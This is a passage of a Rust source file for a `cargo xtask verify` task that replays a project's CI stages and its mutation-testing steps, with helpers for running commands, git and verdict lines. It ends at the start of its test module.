//! `cargo xtask verify`: replays the CI battery, stage by stage.
//!
//! Each stage prints one line, `PASS <name>` or `FAIL <name>` with an optional note in
//! parentheses; a summary line follows. The exit code is the number of failed stages.
//!
//! `--mutants` adds, after the battery, the mutation testing of the diff: cargo-mutants on the
//! `.rs` lines changed since the merge base of `HEAD` and [`upstream`], then Stryker on the
//! gate scripts, as the `gate mutation` workflow runs it, on the changed lines of design/, on
//! style/, on the changed lines of web/, and Pitest on the changed lines of the pure Kotlin of
//! android/ ([`crate::pitest`]). The verdict line of the Rust step notes how many mutants
//! cargo-mutants tested: a pass without mutants shows `0 mutants tested`. The ones of
//! `design-mutation` and of `web-mutation` note how many mutants Stryker tested, or
//! `nothing to mutate`, from the last line that says so in the output of the `mutate-diff.mjs` of
//! the lane; the one of `android-mutation`, how many mutants Pitest tested, or `nothing to
//! mutate`. A mutation stage whose workflow filters the paths of its PRs runs only when the change
//! touches one of them, as on a PR; otherwise its line is `SKIP <name>: <why>`, which is not a
//! failure ([`crate::path_filter`]).
//!
//! Every stage runs a command line of a workflow verbatim, in the environment that the workflow
//! adds to it ([`Stage::env`]). The mutation steps of Rust and Android are the exceptions:
//! `rust.yml` runs the first through `cargo xtask mutants` ([`MUTANTS_CI`]), and `android.yml` the
//! second through `cargo xtask pitest` ([`crate::pitest::CI`]), the same code, which `verify` runs
//! in its own process.
//! What only macOS runs (the iOS app, its UI tests, Muter) stays out of the battery: the tests
//! allow it in a macOS job of `ios.yml` only, as the scripts of a closed list.
//! The tests of this module read the workflows (with [`crate::workflow`]) and fail when a stage
//! is missing from them, when a check of a workflow is missing from the stages, or when a
//! workflow holds something that could change a command without the stages seeing it.
//!
//! `--offline` adds, to each command that has one, the flag that keeps it off the network. It
//! needs caches filled by an online run, and it reads the local advisory database, which can be
//! older than the CI's: an offline run is a fallback, not the final check.
//!
//! The pass of the fuzz-check stage counts the fuzz workspaces, as `cargo xtask fuzz-check` does
//! ([`crate::fuzz::stage_passed`]).
//!
//! The commands write their output to stderr; stdout carries only the verdict lines. The battery
//! runs in the Coder workspace (Linux), which has the tools of `.devcontainer`.

use std::io::{BufRead, BufReader, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

/// Options of `verify`.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub struct Options {
    /// Keep every command off the network when it can be.
    pub offline: bool,
    /// Add the mutation testing of the diff after the battery.
    pub mutants: bool,
}

/// The workflow that runs a stage.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Workflow {
    /// `.github/workflows/rust.yml`.
    Rust,
    /// `.github/workflows/repo.yml`.
    Repo,
    /// `.github/workflows/gate-mutation.yml`.
    GateMutation,
    /// `.github/workflows/ffi.yml`.
    Ffi,
    /// `.github/workflows/design.yml`.
    Design,
    /// `.github/workflows/style.yml`.
    Style,
    /// `.github/workflows/web.yml`.
    Web,
    /// `.github/workflows/ios.yml`.
    Ios,
    /// `.github/workflows/android.yml`.
    Android,
}

impl Workflow {
    /// The name of its file, in `.github/workflows/`.
    #[must_use]
    pub fn file(self) -> &'static str {
        match self {
            Workflow::Rust => "rust.yml",
            Workflow::Repo => "repo.yml",
            Workflow::GateMutation => "gate-mutation.yml",
            Workflow::Ffi => "ffi.yml",
            Workflow::Design => "design.yml",
            Workflow::Style => "style.yml",
            Workflow::Web => "web.yml",
            Workflow::Ios => "ios.yml",
            Workflow::Android => "android.yml",
        }
    }
}

/// A stage of the battery: one command line of a workflow.
#[derive(Debug, Clone, Copy)]
pub struct Stage {
    /// Name on the verdict line.
    pub name: &'static str,
    /// The workflow that runs the same command line.
    pub workflow: Workflow,
    /// Program and arguments, as the workflow writes them.
    pub command: &'static [&'static str],
    /// The flag that keeps the command off the network, and its position in `command`.
    pub offline: Option<(usize, &'static str)>,
}

/// The commit check of `repo.yml`, with the placeholders that stand for the commit range.
pub const COMMITS: &[&str] = &[
    "npx",
    "--no",
    "--",
    "commitlint",
    "--from",
    BASE_SHA,
    "--to",
    HEAD_SHA,
    "--verbose",
];
const BASE_SHA: &str = "\"$BASE_SHA\"";
const HEAD_SHA: &str = "\"$HEAD_SHA\"";

/// The stages, in the order they run. `commits` runs [`COMMITS`] between `npm` and `repo-tests`.
pub const STAGES: &[Stage] = &[
    Stage {
        name: "fmt",
        workflow: Workflow::Rust,
        command: &["cargo", "fmt", "--all", "--check"],
        offline: None,
    },
    Stage {
        name: "clippy",
        workflow: Workflow::Rust,
        command: &[
            "cargo",
            "clippy",
            "--workspace",
            "--all-targets",
            "--all-features",
            "--locked",
            "--",
            "-D",
            "warnings",
        ],
        offline: Some((6, "--offline")),
    },
    Stage {
        name: "doc",
        workflow: Workflow::Rust,
        command: &[
            "cargo",
            "doc",
            "--workspace",
            "--no-deps",
            "--all-features",
            "--locked",
        ],
        offline: Some((6, "--offline")),
    },
    // The core without `std`, for each target and profile (see `crate::no_std`).
    Stage {
        name: "no-std",
        workflow: Workflow::Rust,
        command: &["cargo", "xtask", "no-std"],
        offline: Some((3, "--offline")),
    },
    Stage {
        name: "tests",
        workflow: Workflow::Rust,
        command: &[
            "cargo",
            "nextest",
            "run",
            "--workspace",
            "--all-features",
            "--locked",
            "--no-fail-fast",
        ],
        offline: Some((6, "--offline")),
    },
    Stage {
        name: "doctests",
        workflow: Workflow::Rust,
        command: &[
            "cargo",
            "test",
            "--workspace",
            "--doc",
            "--all-features",
            "--locked",
        ],
        offline: Some((6, "--offline")),
    },
    Stage {
        name: "deny",
        workflow: Workflow::Rust,
        command: &["cargo", "deny", "--locked", "check"],
        offline: Some((2, "--offline")),
    },
    Stage {
        name: "audit",
        workflow: Workflow::Rust,
        command: &["cargo", "audit"],
        offline: Some((2, "--no-fetch")),
    },
    // Each fuzz workspace of the lanes, on the stable toolchain (see `crate::fuzz`).
    Stage {
        name: crate::fuzz::CHECK,
        workflow: Workflow::Rust,
        command: &["cargo", "xtask", "fuzz-check"],
        offline: Some((3, "--offline")),
    },
    // The bindings of the ffi lane against the committed ones (see `crate::bindings`).
    Stage {
        name: crate::bindings::NAME,
        workflow: Workflow::Ffi,
        command: &["cargo", "xtask", "bindings"],
        offline: Some((3, "--offline")),
    },
    // The tests of the wasm crate under Node, with the runner of `.cargo/config.toml`.
    Stage {
        name: "wasm-tests",
        workflow: Workflow::Ffi,
        command: &[
            "cargo",
            "test",
            "-p",
            "schuss-wasm",
            "--target",
            "wasm32-unknown-unknown",
            "--locked",
        ],
        offline: Some((7, "--offline")),
    },
    // The static libraries of the iPhone and its simulator, which Linux builds without Xcode.
    Stage {
        name: "ios",
        workflow: Workflow::Ffi,
        command: IOS[0],
        offline: Some((10, "--offline")),
    },
    Stage {
        name: "ios-sim",
        workflow: Workflow::Ffi,
        command: IOS[1],
        offline: Some((10, "--offline")),
    },
    Stage {
        name: "npm",
        workflow: Workflow::Repo,
        command: &["npm", "ci", "--ignore-scripts"],
        offline: Some((3, "--offline")),
    },
    Stage {
        name: "repo-tests",
        workflow: Workflow::Repo,
        command: &["npm", "run", "test:repo"],
        offline: None,
    },
    Stage {
        name: "actionlint",
        workflow: Workflow::Repo,
        command: &["actionlint"],
        offline: None,
    },
    Stage {
        name: "shellcheck",
        workflow: Workflow::Repo,
        command: &["shellcheck", "scripts/cloud/setup.sh"],
        offline: None,
    },
    // npm has no offline audit: with `--offline` the script still asks the registry, and fails
    // without the network rather than passing unchecked.
    Stage {
        name: "npm-audit",
        workflow: Workflow::Repo,
        command: &["node", "scripts/ci/npm-audit.mjs"],
        offline: None,
    },
    // The design lane has its own lockfile, read with `--prefix` from the root: a workflow
    // cannot change the directory of a step.
    Stage {
        name: "design-npm",
        workflow: Workflow::Design,
        command: &["npm", "--prefix", "design", "ci", "--ignore-scripts"],
        offline: Some((5, "--offline")),
    },
    Stage {
        name: "design-tests",
        workflow: Workflow::Design,
        command: &["npm", "--prefix", "design", "test"],
        offline: None,
    },
    Stage {
        name: "design-dist",
        workflow: Workflow::Design,
        command: &["npm", "--prefix", "design", "run", "check"],
        offline: None,
    },
    // As npm-audit: without the network, the stage fails.
    Stage {
        name: "design-audit",
        workflow: Workflow::Design,
        command: &["node", "scripts/ci/npm-audit.mjs", "design"],
        offline: None,
    },
    // The map style of the design lane, with its own lockfile, from the root as well.
    Stage {
        name: "style-npm",
        workflow: Workflow::Style,
        command: &["npm", "--prefix", "style", "ci", "--ignore-scripts"],
        offline: Some((5, "--offline")),
    },
    Stage {
        name: "style-tests",
        workflow: Workflow::Style,
        command: &["npm", "--prefix", "style", "test"],
        offline: None,
    },
    Stage {
        name: "style-dist",
        workflow: Workflow::Style,
        command: &["npm", "--prefix", "style", "run", "check"],
        offline: None,
    },
    // As npm-audit: without the network, the stage fails.
    Stage {
        name: "style-audit",
        workflow: Workflow::Style,
        command: &["node", "scripts/ci/npm-audit.mjs", "style"],
        offline: None,
    },
    // The web lane, from the root as well. Its end-to-end tests need the build of the stage before,
    // and the browser of Playwright, which the image has ([`PLAYWRIGHT_INSTALL`]).
    Stage {
        name: "web-npm",
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "ci", "--ignore-scripts"],
        offline: Some((5, "--offline")),
    },
    Stage {
        name: "web-format",
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "run", "format:check"],
        offline: None,
    },
    Stage {
        name: "web-lint",
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "run", "lint"],
        offline: None,
    },
    Stage {
        name: "web-types",
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "run", "typecheck"],
        offline: None,
    },
    Stage {
        name: "web-tests",
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "test"],
        offline: None,
    },
    Stage {
        name: "web-build",
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "run", "build"],
        offline: None,
    },
    Stage {
        name: "web-e2e",
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "run", "e2e"],
        offline: None,
    },
    // As npm-audit: without the network, the stage fails.
    Stage {
        name: "web-audit",
        workflow: Workflow::Web,
        command: &["node", "scripts/ci/npm-audit.mjs", "web"],
        offline: None,
    },
    // The Swift of the ios lane that Linux runs: its format, and the tests of SchussKit, the
    // logic of the app. The app itself builds on macOS only, in the macOS jobs of ios.yml. The
    // package has no dependency: neither command goes to the network.
    Stage {
        name: "ios-format",
        workflow: Workflow::Ios,
        command: &["swift", "format", "lint", "--strict", "--recursive", "ios"],
        offline: None,
    },
    Stage {
        name: IOS_KIT,
        workflow: Workflow::Ios,
        command: &[
            "swift",
            "test",
            "--package-path",
            "ios/SchussKit",
            "-Xswiftc",
            "-warnings-as-errors",
        ],
        offline: None,
    },
    // The scripts that only the macOS jobs of ios.yml run, each named: a stage runs without a
    // shell, which would expand a glob. A test checks that the list is every script of the lane.
    Stage {
        name: "ios-shellcheck",
        workflow: Workflow::Ios,
        command: &[
            "shellcheck",
            "ios/scripts/generate.sh",
            "ios/scripts/ipa.sh",
            "ios/scripts/mutate.sh",
            "ios/scripts/muter-verdict.sh",
            "ios/scripts/simulator.sh",
            "ios/scripts/test.sh",
            "ios/scripts/xcframework.sh",
            "ios/scripts/xcode.sh",
        ],
        offline: None,
    },
    // The android lane, from the root as well: `sh` runs the Gradle wrapper whatever its mode in
    // git, and `-p` gives Gradle the project. `verify`, the aggregate of android/build.gradle.kts,
    // runs ktlint, Android Lint, the JVM tests (the call of the Rust core through the Kotlin
    // bindings and JNA included), the screenshots of Paparazzi and the debug build with its `.so`.
    Stage {
        name: "android",
        workflow: Workflow::Android,
        command: &[
            "sh",
            "android/gradlew",
            "-p",
            "android",
            "--continue",
            "verify",
        ],
        offline: Some((5, "--offline")),
    },
    // As npm-audit: OSV-Scanner reads the advisories online, and fails without the network. It
    // reads the Gradle lockfiles and the verification metadata of android/.
    Stage {
        name: "android-audit",
        workflow: Workflow::Android,
        command: &["osv-scanner", "scan", "source", "--recursive", "android"],
        offline: None,
    },
];

/// The command lines that build the static library of the ffi crate for iOS, which Xcode links.
const IOS: [&[&str]; 2] = [
    &[
        "cargo",
        "rustc",
        "-p",
        "schuss-ffi",
        "--lib",
        "--crate-type",
        "staticlib",
        "--target",
        "aarch64-apple-ios",
        "--locked",
    ],
    &[
        "cargo",
        "rustc",
        "-p",
        "schuss-ffi",
        "--lib",
        "--crate-type",
        "staticlib",
        "--target",
        "aarch64-apple-ios-sim",
        "--locked",
    ],
];

/// The line of `web.yml` that installs the browser of the end-to-end tests: Chromium's headless
/// shell of the `@playwright/test` of `web/package-lock.json`, with its system libraries. No stage
/// replays it: it installs system packages (apt, as root), and the Coder image has the same browser,
/// which `xtask/tests/ci_pins.rs` checks.
pub const PLAYWRIGHT_INSTALL: &[&str] = &[
    "npm",
    "--prefix",
    "web",
    "exec",
    "--",
    "playwright",
    "install",
    "--with-deps",
    "--only-shell",
    "chromium",
];

/// The stages that `--mutants` adds, after its Rust mutation step, `mutants`.
pub const MUTATION_STAGES: &[Stage] = &[
    Stage {
        name: "gate-mutation",
        workflow: Workflow::GateMutation,
        command: &["npm", "run", "test:mutation"],
        offline: None,
    },
    // The changed lines of design/, from the merge base with the upstream of `run_mutants`.
    Stage {
        name: DESIGN_MUTATION,
        workflow: Workflow::Design,
        command: &["npm", "--prefix", "design", "run", "test:mutation"],
        offline: None,
    },
    Stage {
        name: "style-mutation",
        workflow: Workflow::Style,
        command: &["npm", "--prefix", "style", "run", "test:mutation"],
        offline: None,
    },
    // The changed lines of web/, from the merge base with the upstream of `run_mutants`.
    Stage {
        name: WEB_MUTATION,
        workflow: Workflow::Web,
        command: &["npm", "--prefix", "web", "run", "test:mutation"],
        offline: None,
    },
    // Pitest on the changed lines of android/, run in this process ([`crate::pitest::step`]).
    Stage {
        name: crate::pitest::NAME,
        workflow: Workflow::Android,
        command: crate::pitest::CI,
        offline: Some((3, "--offline")),
    },
];

/// Name of the Rust mutation step of `--mutants`.
const MUTANTS_NAME: &str = "mutants";

/// Names of the mutation stages of design/ and of web/, whose pass notes what the
/// `mutate-diff.mjs` of the lane says (`design/mutate-diff.mjs`, `web/scripts/mutate-diff.mjs`).
const DESIGN_MUTATION: &str = "design-mutation";
const WEB_MUTATION: &str = "web-mutation";

/// Name of the stage of the tests of `SchussKit`, whose workflow sets their time zone.
const IOS_KIT: &str = "ios-kit";

/// The command line of the CI job that runs the Rust mutation step: `cargo xtask mutants`, the
/// same code as the step of `--mutants`.
pub const MUTANTS_CI: &[&str] = &["cargo", "xtask", "mutants"];

/// Where the Rust mutation step writes the diff it gives to cargo-mutants.
pub const MUTANTS_DIFF: &str = "target/mutants.diff";

/// Name of the commit check, which runs right after the stage named [`COMMITS_AFTER`].
const COMMITS_NAME: &str = "commits";
const COMMITS_AFTER: &str = "npm";

/// Outcome of a stage.
#[derive(Debug, PartialEq, Eq)]
pub enum Verdict {
    /// The stage passed, with an optional note.
    Pass(Option<String>),
    /// The stage failed, with an optional note.
    Fail(Option<String>),
    /// The stage did not run, for the reason of the note: not a failure.
    Skip(String),
}

impl Stage {
    /// What the workflow adds to the environment of the command. The tests of `SchussKit` run in
    /// a time zone other than UTC: the files of a recording are named in UTC, and a system in UTC,
    /// as the runners and the Coder workspace are, would hide a name written in its time zone.
    #[must_use]
    pub fn env(&self) -> &'static [(&'static str, &'static str)] {
        if self.name == IOS_KIT {
            &[("TZ", "Pacific/Kiritimati")]
        } else {
            &[]
        }
    }

    /// The command line to run, with the offline flag when asked for and available.
    #[must_use]
    pub fn argv(&self, offline: bool) -> Vec<&'static str> {
        let mut argv = self.command.to_vec();
        if let (true, Some((position, flag))) = (offline, self.offline) {
            argv.insert(position, flag);
        }
        argv
    }
}

/// The stage names, in the order they run.
#[must_use]
pub fn stage_names(options: Options) -> Vec<&'static str> {
    steps(options).map(Step::name).collect()
}

/// A step of the battery: a stage, the commit check, or the Rust mutation step.
#[derive(Debug, Clone, Copy)]
enum Step {
    Stage(&'static Stage),
    Commits,
    Mutants,
}

impl Step {
    fn name(self) -> &'static str {
        match self {
            Step::Stage(stage) => stage.name,
            Step::Commits => COMMITS_NAME,
            Step::Mutants => MUTANTS_NAME,
        }
    }

    fn run(self, offline: bool) -> Verdict {
        let root = root();
        // A mutation stage runs only when the change touches the paths of its workflow, as on a PR.
        if let Step::Stage(stage) = self
            && MUTATION_STAGES
                .iter()
                .any(|mutation| mutation.name == stage.name)
            && let Some(verdict) = crate::path_filter::skip(root, stage.workflow, &upstream())
        {
            return verdict;
        }
        match self {
            Step::Stage(stage) if matches!(stage.name, DESIGN_MUTATION | WEB_MUTATION) => {
                run_noted(root, &stage.argv(offline), mutate_diff_note)
            }
            Step::Stage(stage) if stage.name == crate::pitest::NAME => {
                crate::pitest::step(root, offline)
            }
            Step::Stage(stage) => match run_command_with(root, &stage.argv(offline), stage.env()) {
                Verdict::Pass(None) if stage.name == crate::fuzz::CHECK => {
                    crate::fuzz::stage_passed(&crate::fuzz::search_root())
                }
                verdict => verdict,
            },
            Step::Commits => run_commits(root),
            Step::Mutants => run_mutants(root, offline),
        }
    }
}

/// The root of the repository: every step runs there, wherever `cargo xtask` was started.
#[must_use]
pub fn root() -> &'static Path {
    let xtask = Path::new(env!("CARGO_MANIFEST_DIR"));
    xtask.parent().unwrap_or(xtask)
}

/// The arguments of the cargo command that gives its target directory, before `--offline`.
pub const METADATA: [&str; 5] = ["metadata", "--format-version", "1", "--no-deps", "--locked"];

/// Cargo's target directory for the workspace at `root`, as `cargo metadata` gives it: cargo
/// counts `CARGO_TARGET_DIR`, `CARGO_BUILD_TARGET_DIR` and `build.target-dir` of its config.
///
/// # Errors
///
/// When cargo fails, or gives no target directory; the reason says which.
pub fn target_dir(root: &Path, offline: bool) -> Result<PathBuf, String> {
    let mut args = METADATA.to_vec();
    if offline {
        args.push("--offline");
    }
    target_directory(&program_output(root, "cargo", &args)?)
}

/// The `target_directory` of `metadata`, the output of `cargo metadata`.
///
/// # Errors
///
/// When `metadata` is not JSON, or has no `target_directory` string at its top level.
pub fn target_directory(metadata: &str) -> Result<PathBuf, String> {
    let metadata: serde_json::Value =
        serde_json::from_str(metadata).map_err(|error| format!("cargo metadata: {error}"))?;
    metadata
        .get("target_directory")
        .and_then(serde_json::Value::as_str)
        .map(PathBuf::from)
        .ok_or_else(|| "cargo metadata gave no target_directory".to_owned())
}

/// The steps in the order they run.
fn steps(options: Options) -> impl Iterator<Item = Step> {
    let battery = STAGES.iter().flat_map(|stage| {
        let commits = (stage.name == COMMITS_AFTER).then_some(Step::Commits);
        std::iter::once(Step::Stage(stage)).chain(commits)
    });
    let mutation = std::iter::once(Step::Mutants).chain(MUTATION_STAGES.iter().map(Step::Stage));
    battery.chain(mutation.filter(move |_| options.mutants))
}

/// The cargo-mutants command line of the Rust mutation step.
#[must_use]
pub fn mutants_command(offline: bool) -> Vec<&'static str> {
    let mut argv = vec![
        "cargo",
        "mutants",
        "--in-diff",
        MUTANTS_DIFF,
        "--test-tool",
        "nextest",
        "--all-features",
        // The copy keeps .git: tests of xtask list the files of the repository with git.
        "--copy-vcs=true",
        "--cargo-arg=--locked",
    ];
    if offline {
        argv.push("--cargo-arg=--offline");
    }
    argv
}

/// [`COMMITS`] with the commit range filled in.
#[must_use]
pub fn commits_command<'a>(base: &'a str, head: &'a str) -> Vec<&'a str> {
    COMMITS
        .iter()
        .map(|arg| match *arg {
            BASE_SHA => base,
            HEAD_SHA => head,
            other => other,
        })
        .collect()
}

/// Runs the whole battery, printing to stdout, and returns the number of failed stages.
#[must_use]
pub fn run(options: Options) -> u8 {
    drive(
        "verify",
        steps(options).map(|step| (step.name(), step.run(options.offline))),
        &mut std::io::stdout(),
    )
}

/// Runs the Rust mutation step alone, printing to stdout, and returns 1 when it fails.
#[must_use]
pub fn run_mutation(offline: bool) -> u8 {
    let step = Step::Mutants;
    drive(
        MUTANTS_NAME,
        std::iter::once((step.name(), step.run(offline))),
        &mut std::io::stdout(),
    )
}

/// Prints one verdict line per result as each comes, then the summary line, which starts with
/// `task` and counts the skipped stages apart, when there are some. Returns the number of failed
/// stages, at most 255.
pub fn drive(
    task: &str,
    results: impl IntoIterator<Item = (&'static str, Verdict)>,
    out: &mut impl Write,
) -> u8 {
    let mut passed = 0_usize;
    let mut skipped = 0_usize;
    let mut failed = Vec::new();
    for (name, verdict) in results {
        // A broken stdout must not stop the battery: the exit code still tells the result.
        let _ = writeln!(out, "{}", verdict_line(name, &verdict));
        match verdict {
            Verdict::Pass(_) => passed += 1,
            Verdict::Fail(_) => failed.push(name),
            Verdict::Skip(_) => skipped += 1,
        }
    }
    let skipped = if skipped == 0 {
        String::new()
    } else {
        format!(", {skipped} skipped")
    };
    let _ = if failed.is_empty() {
        writeln!(out, "{task}: {passed} passed{skipped}, 0 failed")
    } else {
        writeln!(
            out,
            "{task}: {passed} passed{skipped}, {} failed ({})",
            failed.len(),
            failed.join(", ")
        )
    };
    u8::try_from(failed.len()).unwrap_or(u8::MAX)
}

/// The verdict line of a stage.
#[must_use]
pub fn verdict_line(name: &str, verdict: &Verdict) -> String {
    let (label, note) = match verdict {
        Verdict::Pass(note) => ("PASS", note),
        Verdict::Fail(note) => ("FAIL", note),
        Verdict::Skip(note) => return format!("SKIP {name}: {note}"),
    };
    match note {
        Some(note) => format!("{label} {name} ({note})"),
        None => format!("{label} {name}"),
    }
}

/// Runs a command line in `dir`, its output streamed live to stderr: stdout is kept for the
/// verdict lines, and a closed stdout cannot kill the command.
#[must_use]
pub fn run_command(dir: &Path, argv: &[&str]) -> Verdict {
    run_command_with(dir, argv, &[])
}

/// [`run_command`], with `env` added to the environment of the command.
#[must_use]
pub fn run_command_with(dir: &Path, argv: &[&str], env: &[(&str, &str)]) -> Verdict {
    let Some((program, arguments)) = argv.split_first() else {
        return Verdict::Fail(Some("empty command".to_owned()));
    };
    let status = Command::new(program)
        .current_dir(dir)
        .args(arguments)
        .envs(env.iter().copied())
        .stdout(std::io::stderr())
        .status();
    match status {
        Ok(status) if status.success() => Verdict::Pass(None),
        Ok(_) => Verdict::Fail(None),
        Err(error) => Verdict::Fail(Some(format!("could not start {program}: {error}"))),
    }
}

/// Runs the commit check of the repository in `dir`, on the commits since the merge base of
/// `HEAD` and `origin/main`.
#[must_use]
pub fn run_commits(dir: &Path) -> Verdict {
    match git_output(dir, &["merge-base", "HEAD", "origin/main"]) {
        Ok(base) => run_command(dir, &commits_command(base.trim(), "HEAD")),
        Err(reason) => Verdict::Fail(Some(reason)),
    }
}

/// Runs cargo-mutants in `dir` on the `.rs` lines changed since the merge base of `HEAD` and
/// [`upstream`]. Fails without mutating when a `.rs` file is untracked: `git diff` would leave
/// it out, and its mutants with it.
#[must_use]
pub fn run_mutants(dir: &Path, offline: bool) -> Verdict {
    let base = match git_output(dir, &["merge-base", "HEAD", &upstream()]) {
        Ok(base) => base,
        Err(reason) => return Verdict::Fail(Some(reason)),
    };
    let untracked = match git_output(
        dir,
        &["ls-files", "--others", "--exclude-standard", "--", "*.rs"],
    ) {
        Ok(untracked) => untracked,
        Err(reason) => return Verdict::Fail(Some(reason)),
    };
    let untracked: Vec<&str> = untracked.lines().filter(|line| !line.is_empty()).collect();
    if !untracked.is_empty() {
        return Verdict::Fail(Some(format!(
            "untracked files left out of the diff: {}; run `git add -N .` first",
            untracked.join(", ")
        )));
    }
    if let Err(error) = std::fs::create_dir_all(dir.join("target")) {
        return Verdict::Fail(Some(format!("could not create target: {error}")));
    }
    let output = format!("--output={MUTANTS_DIFF}");
    // The diff cargo-mutants reads, whatever the user's git config says about colours, external
    // diff tools, relative paths or prefixes.
    let diff = [
        "diff",
        "--no-color",
        "--no-ext-diff",
        "--no-relative",
        "--src-prefix=a/",
        "--dst-prefix=b/",
        &output,
        base.trim(),
        "--",
        "*.rs",
    ];
    if let Err(reason) = git_output(dir, &diff) {
        return Verdict::Fail(Some(reason));
    }
    run_cargo_mutants(dir, &mutants_command(offline))
}

/// The branch the mutated diff starts from: in the CI of a PR, the branch the PR merges into
/// (`GITHUB_BASE_REF`, another branch than `main` for a stacked PR); `origin/main` elsewhere.
#[must_use]
pub fn upstream() -> String {
    match std::env::var("GITHUB_BASE_REF") {
        Ok(branch) if !branch.is_empty() => format!("origin/{branch}"),
        _ => "origin/main".to_owned(),
    }
}

/// Runs the command line `argv` in `dir`, its stdout copied to stderr line by line, like the output
/// of [`run_command`], and each line given to `line`. Whether the command passed, or a verdict when
/// it could not start.
fn run_streamed(dir: &Path, argv: &[&str], mut line: impl FnMut(&str)) -> Result<bool, Verdict> {
    let Some((program, arguments)) = argv.split_first() else {
        return Err(Verdict::Fail(Some("empty command".to_owned())));
    };
    let child = Command::new(program)
        .current_dir(dir)
        .args(arguments)
        .stdout(Stdio::piped())
        .spawn();
    let mut child = match child {
        Ok(child) => child,
        Err(error) => {
            return Err(Verdict::Fail(Some(format!(
                "could not start {program}: {error}"
            ))));
        }
    };
    if let Some(stdout) = child.stdout.take() {
        for read in BufReader::new(stdout).split(b'\n').map_while(Result::ok) {
            let read = String::from_utf8_lossy(&read);
            // A broken stderr must not stop the command: the verdict still comes.
            let _ = writeln!(std::io::stderr(), "{read}");
            line(&read);
        }
    }
    Ok(child.wait().is_ok_and(|status| status.success()))
}

/// Runs the cargo-mutants command line `argv` in `dir`, as [`run_streamed`] does. A pass notes how
/// many mutants it tested, from its summary line; without one, as on a diff without mutants, the
/// note says 0. A pass that announced mutants (`Found 2 mutants to test`) but printed no summary
/// fails.
fn run_cargo_mutants(dir: &Path, argv: &[&str]) -> Verdict {
    let mut tested = None;
    let mut found = 0;
    let passed = run_streamed(dir, argv, |line| {
        tested = mutants_tested(line).or(tested.take());
        found = mutants_found(line).unwrap_or(found);
    });
    match passed {
        Ok(true) => match tested {
            Some(tested) => Verdict::Pass(Some(tested)),
            // A summary that changed with a new cargo-mutants must not read as a pass without
            // mutants.
            None if found > 0 => Verdict::Fail(Some(format!(
                "cargo-mutants found {found} mutants to test, but printed no summary"
            ))),
            None => Verdict::Pass(Some("0 mutants tested".to_owned())),
        },
        Ok(false) => Verdict::Fail(None),
        Err(verdict) => verdict,
    }
}

/// Runs the command line `argv` in `dir`, as [`run_streamed`] does. A pass notes the last note
/// that `note` reads in a line of its stdout, and fails without one: it must say what it did.
fn run_noted(dir: &Path, argv: &[&str], note: fn(&str) -> Option<String>) -> Verdict {
    let mut noted = None;
    match run_streamed(dir, argv, |line| noted = note(line).or(noted.take())) {
        Ok(true) => noted.map_or_else(
            || Verdict::Fail(Some("it did not say what it tested".to_owned())),
            |noted| Verdict::Pass(Some(noted)),
        ),
        Ok(false) => Verdict::Fail(None),
        Err(verdict) => verdict,
    }
}

/// The note of a line of the `mutate-diff.mjs` of design/ or of web/: `35 mutants tested` for
/// `mutate-diff: 35 mutants tested`, `nothing to mutate` for `mutate-diff: nothing to mutate, no
/// line changed since …`; `None` for any other line.
fn mutate_diff_note(line: &str) -> Option<String> {
    let said = line.strip_prefix("mutate-diff: ")?;
    if said.starts_with("nothing to mutate") {
        return Some("nothing to mutate".to_owned());
    }
    mutants_tested(said)
}

/// The count of the line where cargo-mutants announces its mutants: 2 for
/// `Found 2 mutants to test`; `None` for any other line.
fn mutants_found(line: &str) -> Option<u64> {
    let mut words = line.split_whitespace();
    if words.next()? != "Found" {
        return None;
    }
    let count = words.next()?.parse().ok()?;
    let rest: Vec<&str> = words.collect();
    matches!(rest.as_slice(), ["mutant" | "mutants", "to", "test"]).then_some(count)
}

/// The count of the summary line of cargo-mutants: `2 mutants tested` for
/// `2 mutants tested in 6s: 2 caught`; `None` for any other line.
fn mutants_tested(line: &str) -> Option<String> {
    let mut words = line.split_whitespace();
    let count: u64 = words.next()?.parse().ok()?;
    let noun = words.next()?;
    let summary = matches!(noun, "mutant" | "mutants") && words.next() == Some("tested");
    summary.then(|| format!("{count} {noun} tested"))
}

/// Runs `git` with `args` in `dir` and returns its stdout, or a one-line reason.
///
/// # Errors
///
/// When git cannot start or exits with a failure; the reason carries its first stderr line.
pub fn git_output(dir: &Path, args: &[&str]) -> Result<String, String> {
    program_output(dir, "git", args)
}

/// Runs `program` with `args` in `dir` and returns its stdout, or a one-line reason.
///
/// # Errors
///
/// When the program cannot start or exits with a failure; the reason carries its first stderr
/// line.
pub fn program_output(dir: &Path, program: &str, args: &[&str]) -> Result<String, String> {
    let output = Command::new(program)
        .current_dir(dir)
        .args(args)
        .output()
        .map_err(|error| format!("could not start {program}: {error}"))?;
    if output.status.success() {
        return Ok(String::from_utf8_lossy(&output.stdout).into_owned());
    }
    let stderr = String::from_utf8_lossy(&output.stderr);
    let first = stderr
        .lines()
        .map(str::trim)
        .find(|line| !line.is_empty())
        .unwrap_or("no message");
    Err(format!("{program} {} failed: {first}", args.join(" ")))
}

#[cfg(test)]
mod tests {
    use std::path::{Path, PathBuf};
    use std::process::Command;

    use super::{
        COMMITS, METADATA, MUTANTS_CI, MUTATION_STAGES, Options, PLAYWRIGHT_INSTALL, STAGES,
        Verdict, Workflow, commits_command, drive, git_output, mutants_command, mutants_found,
        mutants_tested, mutate_diff_note, root, run_cargo_mutants, run_command, run_commits,
        stage_names, target_directory, verdict_line,
    };
    use crate::workflow::{self, Step};

    const RUST_YML: &str = include_str!("../../.github/workflows/rust.yml");
    const REPO_YML: &str = include_str!("../../.github/workflows/repo.yml");
    const GATE_MUTATION_YML: &str = include_str!("../../.github/workflows/gate-mutation.yml");
    const FFI_YML: &str = include_str!("../../.github/workflows/ffi.yml");
    const DESIGN_YML: &str = include_str!("../../.github/workflows/design.yml");
    const STYLE_YML: &str = include_str!("../../.github/workflows/style.yml");
    const WEB_YML: &str = include_str!("../../.github/workflows/web.yml");
    const IOS_YML: &str = include_str!("../../.github/workflows/ios.yml");
